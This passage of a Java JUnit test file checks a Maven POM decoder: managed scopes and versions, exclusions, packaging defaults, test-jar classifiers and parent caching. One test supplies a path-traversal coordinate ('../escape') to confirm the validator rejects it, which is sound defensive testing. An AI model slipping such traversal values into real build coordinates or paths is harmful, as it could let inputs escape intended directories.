              </dependencies>
            </project>
            """.formatted(declaredVersion == null ? "" : "<version>" + declaredVersion + "</version>",
                declaredScope == null ? "" : "<scope>" + declaredScope + "</scope>",
                exclusions == null ? "" : exclusions);
    }

    private static Pom decodeWithParent(String scope, String extra, String version,
                                        String declaredScope, String exclusions) {
        return Poms.decode("com.example", "child", "1.0.0",
                "https://repo.maven.apache.org/maven2/",
                source("com.example:parent:1.0.0", parentWithManaged(scope, extra),
                        "com.example:child:1.0.0",
                        childWith(version, declaredScope, exclusions)));
    }

    @Test
    void aManagedTestScopeDropsTheDependency() {
        // neither scope nor version declared: both came from the parent
        Pom pom = decodeWithParent("test", "", null, null, null);

        assertTrue(pom.dependencies().isEmpty(),
                "test scope never propagates: " + pom.dependencies());
    }

    @Test
    void aManagedTestScopeStillWinsWhenTheVersionIsDeclared() {
        // the regression this fixes: a dependency that names a version skips
        // the missing-version branch, so its managed scope used to be ignored
        Pom pom = decodeWithParent("test", "", "3.0.0", null, null);

        assertTrue(pom.dependencies().isEmpty(),
                "a declared version must not hide the managed scope: " + pom.dependencies());
    }

    @Test
    void aManagedRuntimeScopeIsKeptAsRuntime() {
        Pom pom = decodeWithParent("runtime", "", "3.0.0", null, null);

        assertEquals("runtime", dep(pom, "managed").scope());
        assertEquals("3.0.0", dep(pom, "managed").version());
    }

    @Test
    void managedExclusionsApplyEvenWhenTheVersionIsDeclared() {
        Pom pom = decodeWithParent("compile", """
                <exclusions>
                  <exclusion>
                    <groupId>org.example</groupId>
                    <artifactId>noisy</artifactId>
                  </exclusion>
                </exclusions>
                """, "3.0.0", null, null);

        assertEquals(List.of(new PomDependency.Exclusion("org.example", "noisy")),
                dep(pom, "managed").exclusions());
    }

    @Test
    void withoutManagementTheScopeRulesAreUnchanged() {
        Pom pom = Poms.decode("com.example", "plain", "1.0.0",
                "https://repo.maven.apache.org/maven2/", source(
                        "com.example:plain:1.0.0", """
                        <project>
                          <groupId>com.example</groupId>
                          <artifactId>plain</artifactId>
                          <version>1.0.0</version>
                          <dependencies>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>one</artifactId>
                              <version>1.0.0</version>
                            </dependency>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>two</artifactId>
                              <version>2.0.0</version>
                              <scope>runtime</scope>
                            </dependency>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>three</artifactId>
                              <version>3.0.0</version>
                              <scope>test</scope>
                            </dependency>
                          </dependencies>
                        </project>
                        """));

        assertEquals("compile", dep(pom, "one").scope());
        assertEquals("runtime", dep(pom, "two").scope());
        assertTrue(pom.dependencies().stream().noneMatch(d -> d.artifactId().equals("three")),
                "an explicit test scope is still dropped");
    }

    @Test
    void childPackagingDefaultsToJarEvenWhenTheParentIsPom() {
        Pom pom = Poms.decode("com.example", "child", "1.0.0",
                "https://repo.maven.apache.org/maven2/", source(
                        "com.example:parent:1.0.0", """
                        <project>
                          <groupId>com.example</groupId>
                          <artifactId>parent</artifactId>
                          <version>1.0.0</version>
                          <packaging>pom</packaging>
                        </project>
                        """,
                        "com.example:child:1.0.0", """
                        <project>
                          <parent>
                            <groupId>com.example</groupId>
                            <artifactId>parent</artifactId>
                            <version>1.0.0</version>
                          </parent>
                          <artifactId>child</artifactId>
                        </project>
                        """));

        assertEquals("jar", pom.packaging(),
                "Maven packaging is not inherited: a child without <packaging> is a jar");
    }

    @Test
    void anExclusionWithMissingOrInvalidCoordinatesIsRejected() {
        PomException missing = assertThrows(PomException.class, () -> Poms.decode(
                "com.example", "app", "1.0.0", "https://repo.maven.apache.org/maven2/",
                source("com.example:app:1.0.0", """
                    <project>
                      <groupId>com.example</groupId>
                      <artifactId>app</artifactId>
                      <version>1.0.0</version>
                      <dependencies>
                        <dependency>
                          <groupId>org.example</groupId>
                          <artifactId>lib</artifactId>
                          <version>1.0.0</version>
                          <exclusions>
                            <exclusion><groupId>org.example</groupId></exclusion>
                          </exclusions>
                        </dependency>
                      </dependencies>
                    </project>
                    """)));
        assertTrue(missing.getMessage().contains("must have both groupId and artifactId"),
                missing.getMessage());

        PomException traversal = assertThrows(PomException.class, () -> Poms.decode(
                "com.example", "app", "1.0.0", "https://repo.maven.apache.org/maven2/",
                source("com.example:app:1.0.0", """
                    <project>
                      <groupId>com.example</groupId>
                      <artifactId>app</artifactId>
                      <version>1.0.0</version>
                      <dependencies>
                        <dependency>
                          <groupId>org.example</groupId>
                          <artifactId>lib</artifactId>
                          <version>1.0.0</version>
                          <exclusions>
                            <exclusion>
                              <groupId>../escape</groupId>
                              <artifactId>lib</artifactId>
                            </exclusion>
                          </exclusions>
                        </dependency>
                      </dependencies>
                    </project>
                    """)));
        assertTrue(traversal.getMessage().contains("invalid coordinate"),
                traversal.getMessage());
    }

    @Test
    void aDecoderSessionParsesASharedParentOnlyOnce() {
        java.util.Map<String, String> poms = new java.util.LinkedHashMap<>();
        poms.put("com.example:parent:1.0.0", """
                <project>
                  <groupId>com.example</groupId>
                  <artifactId>parent</artifactId>
                  <version>1.0.0</version>
                  <packaging>pom</packaging>
                  <properties><lib.version>1.2.3</lib.version></properties>
                </project>
                """);
        for (String child : List.of("a", "b", "c")) {
            poms.put("com.example:" + child + ":1.0.0", """
                    <project>
                      <parent>
                        <groupId>com.example</groupId>
                        <artifactId>parent</artifactId>
                        <version>1.0.0</version>
                      </parent>
                      <artifactId>%s</artifactId>
                      <dependencies>
                        <dependency>
                          <groupId>org.example</groupId>
                          <artifactId>lib</artifactId>
                          <version>${lib.version}</version>
                        </dependency>
                      </dependencies>
                    </project>
                    """.formatted(child));
        }
        java.util.Map<String, Integer> fetches = new java.util.LinkedHashMap<>();
        PomSource counting = (groupId, artifactId, version, repositoryBase) -> {
            String key = groupId + ":" + artifactId + ":" + version;
            fetches.merge(key, 1, Integer::sum);
            return poms.get(key);
        };
        Poms.Decoder decoder = new Poms.Decoder(counting);
        for (String child : List.of("a", "b", "c")) {
            Pom pom = decoder.decode("com.example", child, "1.0.0",
                    "https://repo.maven.apache.org/maven2/");
            assertEquals("1.2.3", dep(pom, "lib").version());
        }
        assertEquals(1, fetches.get("com.example:parent:1.0.0"),
                "shared parent fetched once per decoder session: " + fetches);
    }

    @Test
    void managedEntriesKeyedByTypeAndClassifierDoNotCollide() {
        // log4j's parent manages log4j-api twice: as a jar and as a test-jar.
        // A coordinate-only key lets the test-jar entry answer for both, which
        // silently drops the runtime dependency.
        Pom pom = Poms.decode("com.example", "child", "1.0.0",
                "https://repo.maven.apache.org/maven2/",
                source("com.example:parent:1.0.0", """
                        <project>
                          <groupId>com.example</groupId>
                          <artifactId>parent</artifactId>
                          <version>1.0.0</version>
                          <packaging>pom</packaging>
                          <dependencyManagement>
                            <dependencies>
                              <dependency>
                                <groupId>org.example</groupId>
                                <artifactId>api</artifactId>
                                <version>2.14.1</version>
                              </dependency>
                              <dependency>
                                <groupId>org.example</groupId>
                                <artifactId>api</artifactId>
                                <version>2.14.1</version>
                                <type>test-jar</type>
                                <scope>test</scope>
                              </dependency>
                            </dependencies>
                          </dependencyManagement>
                        </project>
                        """,
                        "com.example:child:1.0.0", """
                        <project>
                          <parent>
                            <groupId>com.example</groupId>
                            <artifactId>parent</artifactId>
                            <version>1.0.0</version>
                          </parent>
                          <artifactId>child</artifactId>
                          <dependencies>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>api</artifactId>
                            </dependency>
                          </dependencies>
                        </project>
                        """));

        assertEquals("2.14.1", dep(pom, "api").version());
        assertEquals("compile", dep(pom, "api").scope(),
                "the jar entry answers, not the test-jar one");
    }

    @Test
    void testJarTypeDecodesAsJarWithTestsClassifier() {
        Pom pom = Poms.decode("com.example", "lib", "1.0.0",
                "https://repo.maven.apache.org/maven2/", source(
                        "com.example:lib:1.0.0", """
                        <project>
                          <groupId>com.example</groupId>
                          <artifactId>lib</artifactId>
                          <version>1.0.0</version>
                          <dependencies>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>core</artifactId>
                              <version>2.0.0</version>
                              <type>test-jar</type>
                            </dependency>
                          </dependencies>
                        </project>
                        """));

        PomDependency core = dep(pom, "core");
        assertEquals("jar", core.type());
        assertEquals("tests", core.classifier(),
                "test-jar is Maven's tests classifier");
        assertEquals("compile", core.scope());
    }

    @Test
    void managedTestJarAndJarTestsClassifierShareAManagedKey() {
        Pom pom = Poms.decode("com.example", "child", "1.0.0",
                "https://repo.maven.apache.org/maven2/", source(
                        "com.example:parent:1.0.0", """
                        <project>
                          <groupId>com.example</groupId>
                          <artifactId>parent</artifactId>
                          <version>1.0.0</version>
                          <packaging>pom</packaging>
                          <dependencyManagement>
                            <dependencies>
                              <dependency>
                                <groupId>org.example</groupId>
                                <artifactId>api</artifactId>
                                <version>3.1.0</version>
                                <type>test-jar</type>
                              </dependency>
                              <dependency>
                                <groupId>org.example</groupId>
                                <artifactId>kit</artifactId>
                                <version>4.2.0</version>
                                <type>jar</type>
                                <classifier>tests</classifier>
                              </dependency>
                            </dependencies>
                          </dependencyManagement>
                        </project>
                        """,
                        "com.example:child:1.0.0", """
                        <project>
                          <parent>
                            <groupId>com.example</groupId>
                            <artifactId>parent</artifactId>
                            <version>1.0.0</version>
                          </parent>
                          <artifactId>child</artifactId>
                          <dependencies>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>api</artifactId>
                              <type>test-jar</type>
                            </dependency>
                            <dependency>
                              <groupId>org.example</groupId>
                              <artifactId>kit</artifactId>
                              <type>test-jar</type>
                            </dependency>
                          </dependencies>
                        </project>
                        """));

        PomDependency api = dep(pom, "api");
        assertEquals("3.1.0", api.version());
        assertEquals("tests", api.classifier());
        PomDependency kit = dep(pom, "kit");
        assertEquals("4.2.0", kit.version());
        assertEquals("tests", kit.classifier());
    }
}
